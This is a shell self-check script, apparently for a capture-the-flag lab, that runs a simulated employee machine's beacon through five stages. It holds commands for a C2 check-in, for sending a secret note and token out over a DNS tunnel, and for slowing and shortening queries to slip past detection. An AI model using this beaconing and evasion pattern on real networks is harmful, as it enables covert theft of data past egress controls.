#!/bin/sh
# 冷启动自检：验证白名单生效 + 五关 DNS 链跑通。
# 用法：docker compose -f compose.yml up -d --build && sh scripts/check.sh

set -e
cd "$(dirname "$0")/.."

C2=egress-c2
EMP=egress-employee

# 关键：c2 的关卡进度是内存状态机（stage 0~4）。不重启就重复跑会错乱——
# 上一次的 checkin 已经把 stage 推到 1，这次再 checkin 不会重来，L3 就回 ACK。
# 所以每次自检开头强制 restart c2，保证从 stage 0 干净起步。
echo "=== [0] 重启 c2 清空状态机（保证从 stage 0 开始） ==="
docker restart "$C2" >/dev/null

# 等 DNS 真正就绪：从员工机发一次 probe，拿到 flag 才算起来。
# 不能用 bind 探活——bind 成功反而说明 53 端口没被 c2 占着。
echo "=== [0] 等 DNS 就绪 ==="
for i in $(seq 1 20); do
  REPLY=$(docker exec "$EMP" python3 /opt/employee/beacon.py probe 2>/dev/null || true)
  case "$REPLY" in
    *flag*) echo "DNS ready: $REPLY"; break ;;
    *) sleep 1 ;;
  esac
done

echo "=== [L1] TCP 直连应失败，DNS 应通 ==="
docker exec "$EMP" python3 /opt/employee/beacon.py --expect-tcp-blocked
docker exec "$EMP" python3 /opt/employee/beacon.py probe

echo "=== [L2] 上线 checkin ==="
docker exec "$EMP" python3 /opt/employee/beacon.py checkin

echo "=== [L3] 取命令 + 外带 note ==="
docker exec "$EMP" python3 /opt/employee/beacon.py get
docker exec "$EMP" python3 /opt/employee/beacon.py result "EMPLOYEE_HOSTNAME=employee SECRET_NOTE=local-cache-only"

echo "=== [L4] 取命令 + 外带 secret ==="
docker exec "$EMP" python3 /opt/employee/beacon.py get
docker exec "$EMP" python3 /opt/employee/beacon.py result "Q112DNS-TUNNEL-SECRET-CACHE"

echo "=== [L5] 检测模式：长/快查询应被丢，短+慢应通过 ==="
echo "-- 先快速发长 payload（模拟未改马子），应无响应 --"
docker exec "$EMP" python3 /opt/employee/beacon.py --expect-drop
echo "-- 再降频发短 payload（改马子后），应通过 --"
sleep 3
docker exec "$EMP" python3 /opt/employee/beacon.py result "OK"

echo "=== [证据] c2 查询日志 ==="
docker exec "$C2" tail -30 /var/log/c2/queries.log
echo "=== DONE ==="
